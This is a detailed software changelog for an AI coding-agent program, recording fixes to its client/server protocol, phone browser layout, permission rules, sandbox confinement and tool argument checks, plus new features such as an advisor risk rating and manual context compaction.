- **`busy: false` could overtake the answer it was about**, so a client with its input closed left
  without it. `Message::Busy` is how a client learns a turn is over and `kamchatka --connect` with
  a question piped into it leaves when it is told the session has nothing left to do - but the
  connection wrote the voice and the kernel's events from two arms of one `select!`, and nothing
  said which went first. A `busy: false` that won the toss said the turn was done while the
  fragments of it were still queued.

  The records could not stand in for them, which is what makes it the answer that goes missing
  rather than a detail: the log names what happened and does not copy it, so `context.added` says
  an assistant turn exists and not one word of what it said. What the model *said* reaches a client
  as `Message::Progress` and nowhere else. Anything already emitted is now written before any
  message from the voice, numbered and not - the rule the event arm already followed for the
  records, applied to the pair of them.

  It was about one run in seven, on every platform. What found it was
  `the_program_serves_a_socket_and_a_second_one_drives_it` failing on macOS CI, and that test is
  the one that covers it: the session was never wrong - it recorded the answer and ended the turn -
  and neither was the client, which left when it was told there was nothing left to wait for.

- **A connection closed on a peer that is still sending may lose the last thing it was told**, and
  the test for the oversized frame was written as though it could not. The session says why and
  closes; the peer is mid-flood, so the receive buffer holds bytes nobody read, and TCP answers a
  close like that with a reset - which on Windows discards what the peer had already been sent, the
  sentence among it. Draining first would deliver it and is exactly what `MAX_LINE` refuses to do,
  since not reading a peer that floods is the whole point. So the promise is that the connection
  ends rather than that it is told why, which is now what the test asks and what `serve` says.

- **A test helper's import broke the Windows build.** `tests/common`'s `endpoint` is `#[cfg(unix)]`
  - it wants a socket a child process can be pointed at - and the `Arc` it uses was imported at the
  top of the file, where on Windows nothing reaches it. Under the `RUSTFLAGS` this workspace builds
  with that is a failed build, on the one platform nobody here runs and the suite is compiled into
  three ways. The imports are the function's now, beside the ones it already had of its own.

- **The on-screen keyboard covered the prompt.** The page is `height: 100dvh`, and `dvh` is the
  viewport a URL bar grows and shrinks rather than the one a keyboard does - the layout viewport
  does not move when a keyboard opens, so the footer sat underneath it and the box was unreachable
  on the one device this page is for. It reads `window.visualViewport` now and sets the height from
  that, keeping `100dvh` as the fallback where there is no such thing. A log that was scrolled to
  the end stays there across the resize, since a shorter log otherwise keeps the offset it had and
  the last line somebody was reading scrolls away as they tap the box.

  Three more places were measuring the wrong viewport or the wrong thing, and any of them puts the
  box back under the keyboard on its own. The prompt's ceiling was `30vh` in the stylesheet and
  `innerHeight * 0.3` in the script, both of which are the layout viewport - so a box allowed to
  grow to a third of the whole phone grew inside a third of a phone's worth of room; it is a third
  of what is *visible* now, and scrolls inside itself past that. The log needed `min-height: 0`,
  because a flex item does not shrink below its content without it and the log is the one thing
  here that must: room for a growing box comes out of the conversation, never out of the half of
  the page somebody is touching. And the page puts itself back to the top on every resize, because
  a browser bringing a focused box into view scrolls the *layout* viewport - the one that did not
  change - which walks the header off the top and everything under it back down behind the
  keyboard.

- **The header wrapped, and a second row pushed the page down.** A long model name - or a word
  beside it - took the bar to two lines, which moved the chat and the prompt every time the session
  was reconnecting or working. It is one row that never wraps: the model's name ellipsizes, because
  it is the one thing on the row whose length nobody can predict, and the figures and the view
  button keep their places.

- **A client arriving filled the conversation.** `client N attached` and `client N left` were said
  through `App::say`, which puts them in `App::loose` - the conversation, which is in every
  projection handed out afterwards. A browser reconnecting on a flaky link opens a connection a
  second, and `examples/browser.html` asks for exactly that with `retry: 1000`, so the chat filled
  with arrivals until somebody typed `/cleanup`. They are trace lines now, `client.attached` and
  `client.left`, which is the ring a thing that happens once a second belongs in. Nothing is lost:
  `Attached::trace` carries them, so they are rows on the events tab of every client.

- **`/help` described a terminal to callers that have none.** Six of its seven pages are key
  bindings for tabs - `ctrl+p` shows the next request, `g` goes to the top of the trace - and both
  a run down a pipe and a browser on a phone were handed all of them, under the title `the keys`.
  What is left for a reader with no keys is the slash commands, which everybody can type, and that
  is what `/help` gives them now. `help::Section` says per section whether it is about keys, rather
  than the answer being worked out from a name; the loops that have none - `headless.rs` and
  `remote::Server::run` - set `App::keys` themselves, so an embedder driving either gets the same
  thing the program does.

  The headless test for this asserted the opposite and had a reason: a caller handed one page of
  six cannot press `←` for the other five. That was the right answer to the wrong question, and the
  browser is what made the question visible.

- **A page showed one answer twice, and another in two pieces around a typed message.** One
  cause: `examples/browser.html` took fragments that arrived *after* the record ending the answer
  they belonged to, and started a fresh bubble for them underneath whatever had been drawn since. A
  fragment is unnumbered and best-effort while the records are read out of the log and never
  dropped, so a connection that falls behind is caught up on records first and handed the fragments
  it was holding afterwards - which `server.rs` documents, and which the terminal has always
  handled by dropping them once the item exists (`Entry::transient`). The page does now.

  A phone is what made it happen: slow enough to stall the gateway's writes back through the
  session's connection task until it lagged its own subscription. That is the backpressure design
  working exactly as written, with the consequence it says it has.

- **A page drew a message it had sent twice.** `examples/browser.html` renders a line the moment it
  is sent - it has to, because a message handed into a running turn is queued and would otherwise
  be invisible until that turn ended - and then drew it again when `context.added` arrived, because
  the rule for "an item whose words this page has not got" caught its own. It binds the line it
  drew to the item it turns out to be, from whichever of `replied` and `context.added` arrives
  first.

- **A served session greeted every client with the terminal's keyboard shortcuts.** `ctrl+p` shows
  the next request and `F1` lists the keys - said once into the conversation, and therefore into
  every projection every client has been handed since, including a browser with none of those keys
  to press. The condition guarding it asked whether the run was headless, which was the right
  question when there were two loops and a third answer to neither once there were three. Found by
  opening the page.

- **A question answered before the turn that raised it had finished unwinding stopped the session
  for good.** `permission.requested` is broadcast while that turn is still in flight, so an answer
  inside the window was recorded, found `start_turn` refusing because the old turn was still marked
  as running, and was followed by an outcome saying `Deciding` with nothing left to decide. Every
  question answered, no turn running, and nothing that would ever start one. `headless.rs` stays
  out of the window by only answering while the kernel rests; the keys and a socket cannot, because
  a person answers when they answer - so it is closed in `App::on_outcome`, where all three come
  through.

- **A question the `a` sweep let through was decided rather than answered.** `App::decide` answers
  the one somebody looked at through `App::answer`, and then swept the questions queued behind it
  straight into `Kernel::decide` - which is every step of an answer except the one that tells the
  sandbox. A `curl` allowed by a promise about what happens next therefore ran with TCP cut, while
  the record said allowed and nothing named the confinement as the reason. Both go through
  `App::answer` now.

  What reaches the sweep is narrower than it looks: `a` on an `ls` remembers `exec:run` and leaves
  `net:reach` where it was, so a `curl` behind it is still a question and is never swept. It takes
  two calls whose every subject the first answer covered.

- **A resume was the one command a client sent that was answered with nothing.** `Message::Done`
  states the invariant - every command a client sends gets exactly one answer - and `attach` with a
  watermark was the exception: the records after it, and nothing else. `Client::say_to` counts
  every command as owed one, so a client that survived a blip was owed an answer for ever and
  `Client::resting` was false for the rest of the process. Neither of the two things that wait on
  it worked after that: stdin closing no longer detached, and nor did the session going quiet.
  `printf 'a question\n' | kamchatka --connect` over a link that blipped hung instead of leaving
  with the answer.

  A resume is answered with a `done` now, and it carries `busy` - the other thing a reconnecting
  client cannot work out for itself, because a turn may have ended while it was away and no record
  says so. The count is reset per connection as well, for the case the session cannot help with: a
  command in flight when the socket died is owed an answer nobody is going to send, and the session
  never saw it.

- **`--connect`'s `ctrl+c` had one stage, and three places said it had two.** It wrote an
  `interrupt`, printed `asked it to stop; what has arrived is kept, and again detaches`, and then
  did exactly the same thing the next time - and `tokio::signal::ctrl_c` does not put the default
  handler back after the first delivery, so the process would not leave on its own either. It has
  the second stage now, the one `--headless` and the server already carry: the first is for the
  turn, the second detaches, and the session carries on without it. The flag is the connection's
  rather than the client's, so a socket that dropped and came back is a fresh pair of stages -
  otherwise a `ctrl+c` pressed an hour ago detaches somebody from the middle of a turn they are
  watching now.

- **Every attach printed `client N attached` twice.** A connection's subscription to the program's
  own voice was taken when the socket arrived, which is after that line is said and before it is
  broadcast - while the projection carrying the conversation is taken later still, when the
  `attach` reaches the session loop. So the line was in `attached.conversation` and arrived again
  as a `said`, on every attach there has ever been, in `--connect` and in the browser both.
  `Attached::seq` makes the airtight version of this argument about the records; the voice stream
  had the opposite overlap and nothing said so.

  The subscription is taken where the projection is, in the session loop, with nothing in between.
  On a re-attach it is swapped exactly when a fresh projection is handed over: a resume is answered
  with no projection, and the subscription it already has is holding lines nothing else would bring
  back.

## [0.13.0] - 2026-09-19

### added

- `--advise` borrows `KAMCHATKA_API_KEY` where no dedicated key is set **and the session's own
  requests already go to OpenRouter**. `jev` is served there as well as by TypeSafe, so in that one
  configuration the key already paying for the conversation can pay for the questions too, and a
  session that was not given a second key is no longer a session that cannot have an advisor.
  `KAMCHATKA_TYPESAFE_API_KEY` is still checked first, so a session holding both pays TypeSafe.

  The condition is the whole of what makes it safe, because a key is an OpenRouter key by virtue of
  being sent to OpenRouter and not by virtue of the variable it was read from. A session pointed at
  ollama, at Google with `--gemini`, or at a gateway of somebody's own holds a key that service
  issued, and spending it here would hand a third party a credential with no business with them -
  which is what the old refusal to fall back was protecting, pointing the other way. Those sessions
  are refused, and told which address the refusal was about rather than being told they need a key
  while holding one.

  What the fallback does widen is who is told: the arguments `--advise` already sends off the
  machine go to OpenRouter as well as to the model behind it, which is why it is in `--help` beside
  the variable rather than left to the readme.

  The endpoint and the model follow from whichever key was found rather than being read
  independently, since three settings that can disagree are three ways to send a key to a service
  it is not for. `KAMCHATKA_TYPESAFE_BASE_URL` and `KAMCHATKA_TYPESAFE_MODEL` still override each,
  and pointing one at the other service means setting the other too.

- Feature `assisted-shell`, which has the advisor place each command a question is about on a
  three-level rubric - it only looks; it changes something that could be put back; it destroys
  something that cannot be got back or sends something off this machine - and draws that in the
  question in green, yellow or red. It is on top of `advise` rather than beside it and needs
  `--advise` at runtime as well. The line sits in the header, above the arguments and inside the
  region that does not scroll, because a warning that can be paged out of sight is one nobody has
  to have seen; the confidence is printed beside it, since a band is not a fact about the command.
- The rating **decides nothing**: it is never folded into a verdict, so a session with the feature
  on refuses and allows exactly what the same session without it does. Two rules keep it honest in
  the other direction. A score is read by the level it is nearest rather than the one it has
  passed, so a command mostly on the top level is drawn as being on it; and a rating the advisor
  was not sure of is never drawn in green and never drawn safer than it scored, on the grounds
  that a distribution spread across a safety rubric is the advisor saying it could not tell, which
  is not the same as saying a command is safe.
- What it costs is a wider disclosure than `advise` alone, which is why it is a second opt-in and
  not part of the first. `advise` sends a call's arguments only where the standing rules were
  going to *allow* it - in a default session, not one command, since `exec:run` is a question. A
  rating is asked for where they were going to *ask*, which is every command the model writes. A
  call heading for a refusal is still sent nowhere: it has no question to colour, and rating one
  would hand over the arguments of a call that was never going to run.

### fixed

- `u` and `U` work on a context pane a filter has emptied, which is where they are most needed.
  The keys that pick a row need one, so the handler returned early with nothing listed and took
  those two with it: with `f` on, hiding the last row on the screen removed the row and the key
  that would put it back, and the way out - press `f` first - is written nowhere.
- The four tab shortcuts reach past an open search box. The box takes the keys while it is open
  and read every character without `ctrl` as one of its own, `alt` included - so `alt+2` typed a
  `2` into the query instead of going to the context tab, which `/help` promises it does
  everywhere. The handler's own note said a modifier means somebody reaching past the box.
- The context header counts what `f` is holding back rather than what a search is also hiding. The
  figure was every row the list dropped, which with a query running is the two filters together,
  under a label naming `f` as the reason - so items going into the request were reported as not
  being sent. The empty pane has a note about not making that claim; this was the same claim one
  branch further on.
- A pipe inside a table cell stays inside it. Every pipe was read as a column boundary and every
  pipe was trimmed off both ends, so `\|` moved each value after it one column left and the row
  was then cut to the header's width, dropping whatever fell off - and a row opening with an empty
  cell lost it. A table drawn from an answer has to say what the answer said.
- A long trace detail wraps instead of running off the right edge. It was wrapped against the whole
  pane and then had the clock and the name column put in front of it, which is the one pane whose
  promise is that a detail wraps rather than being cut.
- `setup tools` says whether what is cut is kept, rather than promising it always is. `policy`
  reads that setting and this stated the opposite, so a session run `--forget-truncated` got two
  answers from one tool two actions apart - and the one it was likelier to read sends a model
  looking for content the session was told to drop.
- `setup tools` says what cuts a tool that has no row in the limits table. Those are keyed by
  subject and a tool from a server declares none of them, so a session offering nothing else read
  `Nothing here cuts an answer short` while the kernel cut every one of them at its own ceiling.
- A settings file is answered before an endpoint is reached. `Setup::check` is what `wire` asks
  first and what `main` asks before it builds a provider, so a file naming `contxt`, or a path rule
  nothing can match, stops the program by name rather than after a round trip - or, with no API key
  anywhere, rather than being reported as a missing key.
- A second message sent into one running turn says that it replaces the first. The slot holds one
  and the newest wins, which is a decision - being silent about it is not, since the waiting
  message is drawn at the end of the conversation, so the second took that row away and put its
  own there with nothing said. `up` reaches what is waiting, never what it replaced.
- `/step` with a message, typed into a running turn, puts nothing into the context. The text was
  pushed before anything had said whether it could step, so it landed in a turn already running -
  the shape a plain message is held back from, because an item between a call and its result is
  one most of these APIs refuse - and the step was then declined in silence.
- `log`'s `take` counts records, which is what it says it counts. It counted rendered lines, and
  `whole` prints a replaced item's old text entire - so `take: 1` against a record holding three
  lines of it handed back the last of those lines, with no sequence number and no event name in
  front of it, under a header calling that one record.
- `fork` and `setup` refuse an argument the action they name does not read, which the other tools
  have done since the last release. `without` belongs to `ask`, so a `draft` carrying one bought a
  request whose answer read as the experiment the caller asked for and was not one - an ablation
  nobody performed is read as evidence. `shell` asks the same question now, from the same table its
  schema is built from.
- A fork counts the caller's items rather than its own. The count was taken after this tool pushes
  the copy's system instruction, and after `ask` pushes the question, so the figure moved with
  which operation asked for it - and it is there to be compared between runs.
- `setup permissions` says what an undecided rule means, which is not the same for the two kinds.
  One sentence said both stop and ask "whatever the rows above say": true of a server, which is
  consulted beside the rows, and false of a domain, which an exact rule answers for. A model told
  that a read it is allowed will stop does not try it.
- A fork that was given no `without` says nothing of the caller's was taken away, rather than that
  the copy saw everything. The projector repairs the unfinished call out of the copy, so the
  stronger sentence was not true; what the line is for is telling an ablation from a question that
  merely asks the copy to disregard something.
- An `undo` does not walk back over a decision the person has made since. Every other move in
  `context` asks whether an item is theirs to move - a system instruction, a pin they put on - and
  this one went straight to the kernel, so a pin made after the model elided an item came off again
  on the model's next `undo`. Silently, and against the one thing the word promises. What it leaves
  alone is named in the answer.
- Walking a move back is one undo for the person, however many items the move named. It set each
  item's state in a call of its own, so undoing what this tool reported as one change left three
  checkpoints on their stack; the items are grouped by the state they return to. The report names
  each of those states rather than the first one for all of them.
- `ids` refuses a number that is not an item number, and reads the same number twice as one item.
  It dropped whatever it could not read, so `[-1]` arrived as no items at all - which is how a call
  naming none arrives - and `search` with one bad number searched the whole context. The refusal
  for naming items twice reads `ids` and `select` as *given* now, rather than as what they came to:
  a call with both, one of which parsed to nothing, was going through as the other one.
- `steps` outside what a walk takes is refused rather than rounded into range. It was clamped, so
  `steps: 0` walked one change back, a word walked one back, and a hundred walked sixty-four - and
  the schema advertised none of it. It says `from 1 to 64` now.
- The way back from an elision is spelled the way it is sent. The line said `state: "restore"`, from
  when the four moves were one argument with a `state`; they are four actions, and an argument
  nothing reads is refused by name - so a model following the instruction spent the call the
  instruction exists to save.
- An `edit` whose `old` names two places changes neither and says how many it named. The argument
  asks for enough of the surrounding lines to make it the only match and nothing checked, so the
  first was replaced, the second stayed, and the answer read `replaced one occurrence` - which is
  true of the file and reads as the edit being done. That is the half nobody goes back for: a model
  told its change landed does not read the file again. An empty `old` is refused with them, having
  named position zero and put `new` at the front of the file.
- `glob` looks at the file the call named, the way `grep` and `read` do. The policy is asked about
  the path in the call - `.env*` matched it, somebody answered - and the walk then skipped that
  same file and reported it as one a path rule says to ask about. An answer contradicting the
  permission just given is worse than either half of it.
- The two numbers in a search's answer add up. `N file(s) searched` counted a file before the
  search rather than after, so one that would not open or turned out to be binary was reported as
  read through *and* as skipped, and a model adding up a null result got a walk that does not
  reconcile.
- A walk stopped after the two hundredth path says it handed over the first two hundred. It said
  how many it had found and listed the cap's worth, with nothing accounting for the difference.

- Every answer in a batch stands until its call has run. A one-off `yes` to a command that reaches
  the network is permission for that call, and the grants were held sixty-four at a time with the
  oldest dropped - on the reasoning that one turn cannot produce more, which is an assumption about
  a model rather than something this program holds to. Every call in a batch is decided before any
  of them runs, so the sixty-fifth `yes` in one response threw away the first, and that command ran
  with the network cut after somebody had allowed it. They are kept for the batch and emptied at
  the next request, which is the one moment nothing can still be waiting for one.
- A path rule that cannot match is refused where it is entered, rather than drawn on the
  permissions tab as a rule. A rule is a file name in which `*` stands for any run of characters,
  or one directory name with a slash after it; `--allow 'src/**'` reads like the glob `fs` takes,
  is not one, and was compared with file names, which hold no `/`. RUNNING.md offered that as the
  example of a path rule. The refusal names the rule and the grammar, and a `*` before the slash
  goes with it - `secrets*/` is somebody expecting `secrets-old/` to be covered.

- A confined command that could not be confined is not run. The child process is asked to hold
  itself down and then run the command, and it ran it whatever came of the first half - unconfined,
  with the whole filesystem and the network, and with nothing saying so. What the permissions tab
  draws is the startup probe, which is a different call in a different process: `main` only hands
  `shell` a confiner where that probe held, and `Setup` is public, so this is the half that makes
  the guarantee the child's rather than the caller's. It says what happened and leaves with 126.
- `shell` says when the working directory is read-only, which is what a refused `fs:write` makes
  it. `Sandbox::note_for` deliberately says nothing about a refusal naming a path the session
  reaches - such a refusal is the file's own permissions - and that is wrong exactly when the
  session may not write: every write inside the working directory is then the boundary, worded the
  same way. Standard error does not say whether a refusal was a read or a write, so the sentence
  that can be certain is the one in the description, before anything runs.

### changed

- **`provider` is `endpoint`.** `provider::connect`, `provider::gemini::connect`,
  `provider::advise::connect`, `provider::api_key`, `provider::base_url` and
  `provider::configured_limit` are `endpoint::` now. The module holds no provider and has not
  since the dialects became `nachalnik-providers`: what is in it is the four environment variables
  this program reads and the functions that turn them into a connected client. A module called
  `provider` beside a crate of providers reads as the place one is implemented.
- `--deadline` says what it cannot cut short: a command of the operator's own that is waiting on
  the endpoint. `/models` fetches a list, and `/model` and `/provider` finish their switch, inside
  the branch that read the line - so the deadline and `ctrl+c` branches are unreachable until it
  answers. RUNNING.md said it was the one that needs nobody's cooperation; POSTPONED.md says what
  closing it would take and why a `timeout_at` around `App::submit` is not it.
- The note on `confine` no longer says a path that cannot be opened makes `add_rules` fail.
  `landlock`'s `path_beneath_rules` drops such a path and builds the rest, so a `--sandbox-allow`
  directory that has gone away costs its own rule and nothing else; `tests/sandbox.rs` holds the
  dependency to it, that being a fact about somebody else's crate.
- `fs` says the walks obey `.gitignore` and stay out of `.git` without counting either. It said
  they "count what they passed over", and those two are passed over silently - a model told that
  sentence and handed an answer with no skip line concludes nothing was left out.
- The note on `Careful::judges` says what it does about somebody else's tool: a `call` object is
  read through whoever's tool it belongs to, so a foreign argument of that name has its `path` read
  as a path. It can only add a subject, which asks a question nobody needed, where passing it over
  would be a rule that stops being one. Documentation only.
- A `shell` question draws the command as code, with its own joints picked out: the rule down the
  left that a fenced block already gets, its tokens in the same colours, and the `|`, `||`, `&&`
  and `;` that join one stage to the next coloured, because they are what somebody scanning the
  command is looking for. Wrapped as prose it was folded wherever the space ran out and the
  continuation went back to the margin, so the second half of a pipeline sat under `cmd:` looking
  exactly like the next argument, on the one screen whose whole job is saying what is about to
  run; and it wraps at a space rather than cutting mid-word the way a block of code does, since a
  command is one logical line and `cargo build` arriving as `carg` and `o build` helps nobody.
- The joints are read off the command rather than off the highlighter, which is the free option
  and is wrong twice over: `synoptic`'s `sh` mode calls every flag's hyphen an operator - `-n`,
  `-u`, `-5` - and does not tokenise `|` or `;` at all. The reading is quote-aware and declines
  rather than guessing: a separator inside a quote, inside `$(…)` or inside backticks is not a
  joint and is not coloured as one, and an unterminated quote, an unclosed `$(` or a trailing
  backslash means nothing is picked out at all - the panel will not tell somebody a quoted `|` is
  a pipe on the screen where they decide whether to run it. A command that brought its own
  newlines, a heredoc most often, gets the rule and the colours and nothing picked out, because
  what is inside a heredoc is arbitrary text.

## [0.12.0] - 2026-09-17

### added

- `/compact`, which asks the compactor by hand and shows its answer before applying it: every item
  it would take, with the identifier, what it is and what it is holding, and then `y` or `n`. The
  question stands in the prompt's place like a tool's and is pinned rather than modal, so the
  context tab is a keystroke away while it waits and `p` there keeps a row out of the pass. Saying
  yes works the pass out again rather than applying the list that was shown, so a pin made while
  reading it is honoured rather than refused after the fact.

  It is also the only way out of a context too big to send. `context` is the model's own tool and
  reaching it costs a request - the request that is failing - so until now a session that had run
  out of room could only be pruned by hand, item by item.

  `--headless` prints the list and takes it, there being no key to press down a pipe. The opposite
  of what `--on-ask` does with a tool's question, because they are different questions: a tool's is
  the model asking to do something nobody vouched for, and this one is a line the operator typed.
- The context tab says how far over the limit the next request is, when it is over. The corner
  turns red and says the compactor runs first, and has no room for the figure that decides what to
  do next; the difference between "over" and "over by two thousand" is the difference between
  reading forty rows and taking one of them out.
- `grep` answers with the files its matches were in when the lines will not fit, rather than with
  the first few thousand bytes of them. A capped lines answer is filled from wherever the walk
  started and says so, which is why it already advised `files_only`; this takes that advice rather
  than printing it. The saving is the shape that prompted it: four broad searches in one turn, each
  capped at a hundred matches and each still filling its byte limit with context lines, put forty
  thousand tokens into a context in one step.
- A request the model refused for its length says what that length was and how much of it has to
  go. The sentence above it is the server's, and every vendor writes those two numbers in a
  different order; this says what they mean here. It matters because the only other figure in
  front of somebody at that point is the corner, which is the estimate that has just turned out to
  be wrong - and which the same refusal is correcting.

  A request refused *here* gets its own sentence, because it is a different fact. The endpoint's
  is the model's own tokenizer reporting on a request it read; this one is an estimate of a
  request nobody has seen, made by the counter whose being wrong is the reason any of this exists,
  and it says so. "The model read that request as" a number the model was never shown is the kind
  of confident wrong sentence this corner of the program exists to stop.
- `--send-oversized`, and `send-oversized` in a settings file: send a request that looks too long
  for the model anyway, and let the endpoint be the one that says no. Both halves of that check
  can be wrong - the figure is an estimate and the limit is whatever the endpoint advertised.
  `liquid/lfm-2.5-2.6b` is quoted at 65,536 tokens on OpenRouter and routes to a provider whose
  own window is twice that, so a session holding itself to the smaller number refuses requests
  that would have been answered. The flag costs a round trip and buys the endpoint's own count of
  the request, which is worth more than any guess made here.
- `X-OpenRouter-Categories: cli-agent,programming-app` beside the referer and title, which is what
  puts an app in the [marketplace](https://openrouter.ai/apps) rather than only in the rankings.
  Sent only to OpenRouter; `KAMCHATKA_NO_ATTRIBUTION` turns all attribution off. An unrecognised
  category is dropped silently by OpenRouter, so nothing here checks the spelling.

- <kbd>y</kbd> on the context tab, and `/copy [N]`, which hand what an item says to the terminal
  for its clipboard. A screen is a rectangle and a selection over one is a rectangle too, so a
  mouse dragged across the chat pane takes the frame down both sides of every line with it, the
  wrapping of whatever width the window was, and none of what has scrolled past - and getting a
  model's answer out of here meant deleting a `│` from the front and the back of forty lines. This
  is the answer as the context holds it, unwrapped and whole. `/copy` with nothing after it is the
  last thing the model said, which is the one people are usually reaching for, and a command as
  well as a key because on the chat tab a bare `y` is a `y` typed into a message.

  It is OSC 52, an escape sequence rather than a dependency, so it works over `ssh` - the terminal
  at the far end is the one holding the clipboard. What it cannot do is find out whether it
  worked: there is no reply, and a terminal that does not implement it drops it silently. So the
  line says what it did rather than that the clipboard now holds it, and the byte count is the
  receipt. `App::clipboard` is the seam: the app sets the text, the loop that owns a terminal
  writes the sequence, and an embedder gets the text to do its own thing with.
- `context` with `look` takes a `select`, which lists the items a class comes to without moving
  any of them. Until now the selector grammar could only be resolved by using it: `elide` with
  `select: "tool:shell"` said what it had taken after taking it. The listing carries what that
  class is sending and holding against what the whole request carries, and marks the items a move
  would refuse - the person's pins, a system instruction, the turn being spoken in - off the same
  function the move consults, so the preview and the move cannot come apart. 483 bytes a request.

### fixed

- `ids` and `select` in one call are refused rather than half done. `select` won and `ids` was
  dropped without a word, so `elide` with both moved whatever the selector matched and reported
  exactly that - an ordinary answer, with nothing in it saying the numbers were never looked at.
  It is the failure the argument wrapper already refuses one level out, where a call puts
  arguments inside `call` and beside it, for the same reason. The refusal quotes both back and
  says how to spell either.

  The schema cannot say it: mutual exclusion is `oneOf` or `not`, and neither is a keyword both
  dialects one schema goes out in accept - Google's `Schema` is a closed set of fields with
  neither in it. `anyOf` does not say it either, since a branch per argument still matches a call
  carrying both. So each description says it in words and the tool enforces it.

- Four things a tool description left a model to find out by spending a call. `shell` said "long
  output is cut off at the end" and now says at how many bytes, read off the limits table so that
  `/limit exec:run` moves the sentence too. `context`'s `search` and `log`'s `take` say what
  happens when they are left out, which every other argument that has a default already did.
  `log`'s `kinds` said "spelled as the summary spells them", which is the vocabulary behind the
  thing you need the vocabulary to ask for, and now spells two. And `select` gives three of its
  forms where a call is written rather than only in the tool's description above. 198 bytes a
  request, against four ways to spend a turn learning what a sentence could have said.

- A call asked permission for the one thing it does again, rather than for everything its tool can
  do. `context` reading its own items declared every one of its subjects, so `look` at three
  items asked to be allowed `revise` and `elide` too, and `--allow context:look` on its own could
  not look. The same reading fault had the policy miss the two arguments it consults: a `curl` was
  no longer judged against `net:reach`, and a path rule no longer matched the path a call named.
  Both failed towards allowing more, and neither is visible from anywhere but a live session.

- The permissions tab says what a rule covers. `--allow fs` writes a rule about a whole domain, and
  its row read "nothing registered needs it" while the five `fs:*` rows above it each named `fs`; a
  server rule read the same, with every tool it covers sitting above it. A row was only filled
  where a tool declared that exact capability, and no tool declares a bare domain or a server name.
- The permissions tab draws one row per decision, where a domain rule drew one for every operation
  under it as well. `--allow log` in a settings file read `log  allow  log:read` above
  `log:read  allow  log`, each row naming the other in the column beside it, and `--allow setup`
  put four more of them on the screen. Every capability a registered tool declares is a subject
  here, and a rule about the domain above one makes it a *decided* subject, so one answer was
  listed as the rule and again for every operation it reaches. The operations are in the domain
  row's own column, which is where a rule is read. An operation somebody answered about separately
  keeps its row - `--allow fs --deny fs:write` is two decisions - and one nobody has decided is
  still counted along the bottom.
- What a rule covers is never wider than the rule. An operation's row named the tools that declare
  it, which with one tool to a domain is the subject's own first half read back: `fs:glob  allow
  fs` is a rule about one operation reading as an answer about everything the tool does, next to a
  `log  allow  log:read` that reads the other way round. It names the operation now - a domain
  names the operations in it, an operation names itself, and a server or a path rule names the
  tools it binds.
- `mcp:call` is not counted among the subjects a session will stop and ask about. Every tool from
  a server declares it and `Careful::judges` puts the server's own name in its place where this
  program spawned it, so the figure that says how much is still undecided included a subject
  nothing here is ever judged by. A tool declaring it with nobody holding the far end of it is
  still a question and still counts.
- A networked command allowed in a headless run is granted the network. Everything answering a
  permission question means beyond the decision itself lived in the key handler, and that loop has
  no keys - so `--on-ask allow` let a `curl` through and then ran it with TCP cut. Both drivers
  answer through one place now.
- Nothing a tool returns is uncapped. Every tool this program ships has a row in the limits table
  and reads it; a tool from an MCP server has neither, and fell through to a kernel default of *do
  not truncate* - so a session started with `--mcp` had no ceiling at all on what somebody else's
  server could put in its context. It is cut at the same 32,000 bytes as everything else, though
  not yet by a row `/limit` can change.

- An argument the action a call named does not read is refused, rather than ignored. `log` has
  held its arguments to this since it was written; `fs` and `context` now do too, per *operation*
  rather than per tool, because the mistake actually made is an argument that belongs to a sibling:
  `old` on a `read` is `edit`'s, and `ids` on a `note` reads as the item to annotate when `note`
  writes a new one. An ignored argument comes back as a real answer — the answer to the call
  without it — so a read meant to be narrowed arrives as the whole file with nothing saying so.
  The refusal names the operation the argument belongs to when exactly one does; `ids` is seven of
  `context`'s twelve, and naming the first would report the order of a table as a fact about the
  argument.
- `glob` and `grep` obey a `.gitignore` outside a git repository, which is what `fs` has been
  telling models they do. The walker honours one only inside a repository by default, so outside
  one a session was handed build output while its tool definition said it had been spared it. The
  test that covered this was inside this repository, where the walker finds a `.git` two
  directories up; the second one is under `/tmp` and asserts that nothing above it is a repo.
- `/limit` is keyed by subject and now says so wherever it is spelled out: the error for a subject
  with no number asked for a `<tool>`, and `/help` offered `/limit ID BYTES` under a line about
  each tool's output. A limit stopped being a tool's the day one tool did five things.
- The line after `/model` or `/provider` waits for the switch it asked for. Both hand the round
  trips to a task, because a screen should not stop while a new endpoint is asked what it holds -
  and nothing was waiting for that task, so `/provider URL ID` followed by `/model` answered with
  the *old* model, and a message on the next line could be asked of whichever of the two won the
  race. At a keyboard it usually resolved in the gap before somebody typed; down a pipe there is
  no gap, so a script got the losing side as a matter of course. The wait is in `App::submit`, the
  one door every typed line goes through, so a frame drawn mid-switch is still a frame.
- A rule about a domain covers it, and a rule finer than one is about the part it names.
  `--allow context` allows the lot; `--allow context:note` allows a note and says nothing about
  the rest; `--allow context --deny context:revise` is everything but that one. Both halves were
  wrong before, under the tool names the subjects had then. Four of the changing actions shipped
  pre-seeded as questions, so allowing the tool left an `exclude` still asking, with nothing in
  the words to say which four were the exceptions. And naming one action put the rule beside the
  tool's capability rather than in front of it, so the finer rule was read against a subject
  nobody had answered about and granted nothing at all, which is the worst way for a permission
  rule to be wrong: it reads as given. The one thing a finer rule still cannot do is overrule a
  refusal, because the strictest of everything consulted wins and `--deny` is the last word.
- `--compact` below a third asked for a compaction and got nothing. The compactor took its target
  twenty points under its threshold with a flat floor of ten percent, so `--compact 0.15` started
  at fifteen percent of the limit and aimed at ten - and a context between the two was already
  under the target. The pass fired before every request, found nothing worth taking, said so, and
  left the context exactly where it was, for as long as it stayed in that band. The floor is now a
  fraction of the threshold rather than a constant, which cannot rise above it; `Trim::under` is
  the pair and the reason it has to be ordered, in one place instead of at the call site.
- Everything that counts items for a person counts one of them as `1 item`, and every token
  figure beside one is written with its thousands separator: the context tab's own line, a
  resumed or loaded session, and an undo or a redo. `1 items` is the corner of a screen quietly
  saying it is not looking, and somebody who notices has no way to tell whether the figure beside
  it is approximate too - `6 items, ~16342 tokens` was both at once.
- `/limit` marked every `fs` row `not offered` in a session that was offering `fs`, and told
  anybody setting one that the tool had no next call until something added it. The rows are keyed
  `fs:read` and `fs:grep` because what a whole file costs and what a repo-wide search costs are not
  one number; the check against the registry was comparing that key with a tool id, and five of the
  ten rows have not been tool ids since `fs` became one tool.
- `/load` takes every spelling `/save` does. A session is two files, so `/save notes.jsonl` writes
  `notes.json` beside the log it was named after - and `/load notes.jsonl` took its argument at its
  word and went looking for `notes.jsonl.json`, which nothing had ever written. Both go through one
  function now, and it reads the suffix without regard to case the way `attach` reads an extension,
  so `notes.JSON` names the session on a filesystem that does not care how a name is spelled. The
  stem is left exactly as typed, because that half really does name a different file where it does.
